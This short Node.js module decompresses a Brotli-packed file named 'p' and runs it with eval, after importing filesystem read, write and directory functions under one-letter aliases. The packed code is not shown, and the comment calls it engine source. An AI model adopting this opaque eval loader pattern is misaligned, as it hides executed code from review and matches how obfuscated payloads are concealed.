import { brotliDecompressSync as B } from "node:zlib";
import { mkdirSync as mk, readdirSync as rd, readFileSync as rf, writeFileSync as wf } from "node:fs";
import { join as jn } from "node:path";
// p holds the Brotli-packed engine source; unpack it and run it.
eval(B(rf(new URL("./p", import.meta.url))) + "");
